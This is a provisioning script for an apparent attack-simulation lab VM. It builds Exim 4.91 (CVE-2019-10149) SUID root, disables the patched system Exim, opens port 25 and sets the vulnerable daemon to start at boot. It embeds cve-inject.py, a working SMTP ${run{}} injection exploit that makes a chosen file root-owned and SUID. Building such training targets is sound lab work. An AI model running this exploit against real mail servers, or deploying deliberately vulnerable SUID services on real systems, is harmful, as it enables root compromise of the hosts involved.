#!/bin/bash
# Source-build Exim 4.91 (CVE-2019-10149 range: 4.87-4.91) and start it on
# port 25 with SUID root. The vulnerability is in deliver_message(): improper
# validation of recipient addresses allows ${run{}} expansion to execute
# arbitrary commands as root during local delivery of a bounced message. The
# host is exploitable purely because this outdated Exim version is installed
# with SUID root, not because of any misconfiguration.
#
# The stock Metasploit module (exploit/linux/local/exim4_deliver_message_priv_esc)
# has a bug: its exploit() calls payload.encoded_exe which returns nil (that
# method on Msf::EncodedPayload does not produce an ELF by itself). The
# attacker VM deploys a patched copy
# (vagrant/attacker/patches/exim4_deliver_message_priv_esc.rb) that adds the
# Msf::Exploit::EXE mixin and calls generate_payload_exe instead. With the
# patch, both the meterpreter TCP-channel path and the bash /dev/tcp path work
# end-to-end.
#
# The emulation wrapper (privesc_exim_deliver_message in msf_modules.py) still
# uses the custom SMTP injection (cve-inject.py below) for now; switching to
# the patched MSF module is a separate follow-up.
set -e

EXIM_VERSION="${EXIM_VERSION:-4.91}"
EXIM_PREFIX=/opt/exim
EXIM_SPOOL=/var/spool/exim-cve
EXIM_LOG=/var/log/exim-cve
EXIM_PID=/var/run/exim-cve.pid

echo "Installing Exim ${EXIM_VERSION} (CVE-2019-10149)"

id Debian-exim >/dev/null 2>&1 || useradd -r -d /var/spool/exim4 -s /bin/false Debian-exim

if [ ! -x "${EXIM_PREFIX}/bin/exim" ]; then
    export DEBIAN_FRONTEND=noninteractive
    apt-get update -qq || true
    apt-get install -y -qq build-essential libdb-dev 2>&1 | tail -3

    cd /tmp
    [ -f "exim-${EXIM_VERSION}.tar.bz2" ] || \
        wget -q "https://ftp.exim.org/pub/exim/exim4/old/exim-${EXIM_VERSION}.tar.bz2" || \
        wget -q "https://ftp.exim.org/pub/exim/exim4/exim-${EXIM_VERSION}.tar.bz2"

    rm -rf "exim-${EXIM_VERSION}"
    tar xf "exim-${EXIM_VERSION}.tar.bz2"
    cd "exim-${EXIM_VERSION}"

    mkdir -p Local
    cat > Local/Makefile <<MKEOF
BIN_DIRECTORY=${EXIM_PREFIX}/bin
CONFIGURE_FILE=${EXIM_PREFIX}/configure
EXIM_USER=Debian-exim
EXIM_GROUP=Debian-exim
SPOOL_DIRECTORY=${EXIM_SPOOL}
LOG_FILE_PATH=${EXIM_LOG}/%slog
ROUTER_ACCEPT=yes
ROUTER_DNSLOOKUP=yes
ROUTER_IPLITERAL=yes
ROUTER_MANUALROUTE=yes
ROUTER_QUERYPROGRAM=yes
ROUTER_REDIRECT=yes
TRANSPORT_APPENDFILE=yes
TRANSPORT_AUTOREPLY=yes
TRANSPORT_PIPE=yes
TRANSPORT_SMTP=yes
SUPPORT_MAILDIR=yes
SUPPORT_MAILSTORE=yes
LOOKUP_DBM=yes
LOOKUP_LSEARCH=yes
AUTH_PLAINTEXT=yes
HAVE_ICONV=yes
MKEOF

    make -j"$(nproc)" 2>&1 | tail -3
    make install 2>&1 | tail -3
fi

# SUID root -- required for deliver_message() to run commands as root when
# expanding ${run{}} in recipient addresses during local delivery.
chmod u+s "${EXIM_PREFIX}/bin/exim"

mkdir -p "${EXIM_SPOOL}/input" "${EXIM_SPOOL}/msglog" "${EXIM_LOG}"
chown -R Debian-exim:Debian-exim "${EXIM_SPOOL}" "${EXIM_LOG}"

cat > "${EXIM_PREFIX}/configure" <<'CONFEOF'
primary_hostname = target11
domainlist local_domains = @ : localhost : target11
domainlist relay_to_domains =
hostlist relay_from_hosts = 127.0.0.1
acl_smtp_rcpt = acl_check_rcpt
never_users = root
host_lookup = *
rfc1413_hosts = *
rfc1413_query_timeout = 0s
log_file_path = /var/log/exim-cve/%slog
spool_directory = /var/spool/exim-cve

begin acl
acl_check_rcpt:
  accept

begin routers
dnslookup:
  driver = dnslookup
  domains = ! +local_domains
  transport = remote_smtp
  ignore_target_hosts = 0.0.0.0 : 127.0.0.0/8
system_aliases:
  driver = redirect
  data = ${lookup{$local_part}lsearch{/etc/aliases}}
  file_transport = address_file
  pipe_transport = address_pipe
localuser:
  driver = accept
  check_local_user
  transport = local_delivery

begin transports
remote_smtp:
  driver = smtp
local_delivery:
  driver = appendfile
  file = /var/mail/$local_part
  delivery_date_add
  envelope_to_add
  return_path_add
  group = mail
  mode = 0660
address_file:
  driver = appendfile
  delivery_date_add
  envelope_to_add
  return_path_add
address_pipe:
  driver = pipe

begin retry
*  *  F,2h,15m; G,16h,1h,1.5; F,4d,6h

begin rewrite

begin authenticators
CONFEOF

# Write the CVE-2019-10149 SMTP injection helper used by the emulation wrapper.
# Python 3.4-compatible (target runs Ubuntu 14.04).
cat > "${EXIM_PREFIX}/cve-inject.py" <<'PYEOF'
#!/usr/bin/env python3
"""CVE-2019-10149 SMTP injection: chown root + chmod 4755 on a target file."""
import socket
import sys
import time

target_file = sys.argv[1]
cmd = "/bin/sh -c 'chown root %s;chmod 4755 %s'" % (target_file, target_file)
encoded = ""
for byte in cmd.encode():
    encoded += "\\x" + format(byte, "02x")

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
# Fail fast if the daemon is wedged or the TCP stack stalls: without this,
# every recv() blocks forever and the whole injection hangs past the msf
# multi/general/execute 180 s timeout, so the agent sees an empty response
# string instead of a Python traceback it can act on.
s.settimeout(5)
s.connect(("127.0.0.1", 25))
s.recv(1024)

s.sendall(b"HELO localhost\r\n")
s.recv(1024)

s.sendall(b"MAIL FROM:<>\r\n")
s.recv(1024)

rcpt = "RCPT TO:<${run{%s}}@localhost>\r\n" % encoded
s.sendall(rcpt.encode())
time.sleep(1)
s.recv(1024)

s.sendall(b"DATA\r\n")
time.sleep(1)
s.recv(1024)

for i in range(31):
    s.sendall(("Received: %d\r\n" % i).encode())
    time.sleep(0.05)

s.sendall(b".\r\n")
time.sleep(2)
s.recv(1024)

s.sendall(b"QUIT\r\n")
time.sleep(1)
try:
    s.recv(1024)
except Exception:
    pass
s.close()
PYEOF
chmod +x "${EXIM_PREFIX}/cve-inject.py"

# The stock Debian exim4 is a patched build that also listens on :25. It must
# be stopped and kept off across reboots so the vulnerable CVE build owns the
# port; otherwise cve-inject.py reaches the patched MTA and nothing runs as root.
service exim4 stop 2>/dev/null || true
update-rc.d exim4 disable >/dev/null 2>&1 || true

# Stop any stale CVE daemon, then start fresh.
[ -f "${EXIM_PID}" ] && kill "$(cat "${EXIM_PID}")" 2>/dev/null || true
sleep 1
"${EXIM_PREFIX}/bin/exim" -bd -q30m -oP "${EXIM_PID}"

# Open the firewall for SMTP so the attacker subnet can reach the CVE exim.
# metasploitable3 compiles iptables from /etc/iptables.d/* fragments via
# rebuild-iptables (it writes /etc/iptables/rules.v4, restored at boot by
# iptables-persistent). Port 25 is not a stock service, so without this
# fragment the trailing "-A INPUT -j DROP" silently drops every inbound
# connection to exim and the CVE chain can never reach it.
printf -- '-A INPUT -p tcp --dport 25 -j ACCEPT\n' > /etc/iptables.d/1_exim
/usr/sbin/rebuild-iptables || true

# Reboot-persistence: up-exim.sh only runs at provision time, so register a
# sysvinit service that keeps exim4 off and (re)starts the CVE daemon at boot.
cat > /etc/init.d/nasim-exim-cve <<'INITEOF'
#!/bin/sh
### BEGIN INIT INFO
# Provides:          nasim-exim-cve
# Required-Start:    $network $remote_fs
# Required-Stop:     $network $remote_fs
# Default-Start:     2 3 4 5
# Default-Stop:      0 1 6
# Short-Description: Vulnerable Exim 4.91 (CVE-2019-10149) for the NASimEmu lab
### END INIT INFO
case "$1" in
  start)
    service exim4 stop 2>/dev/null || true
    [ -x /opt/exim/bin/exim ] && /opt/exim/bin/exim -bd -q30m -oP /var/run/exim-cve.pid || true
    ;;
  stop)
    [ -f /var/run/exim-cve.pid ] && kill "$(cat /var/run/exim-cve.pid)" 2>/dev/null || true
    rm -f /var/run/exim-cve.pid
    ;;
  *) echo "Usage: $0 {start|stop}"; exit 1 ;;
esac
exit 0
INITEOF
chmod 755 /etc/init.d/nasim-exim-cve
update-rc.d nasim-exim-cve defaults >/dev/null 2>&1 || true

echo "Exim installed: $("${EXIM_PREFIX}/bin/exim" --version 2>&1 | grep 'Exim version')"
echo "Listening: $(ss -tlnp 2>/dev/null | grep ':25 ' || echo 'NOT LISTENING')"
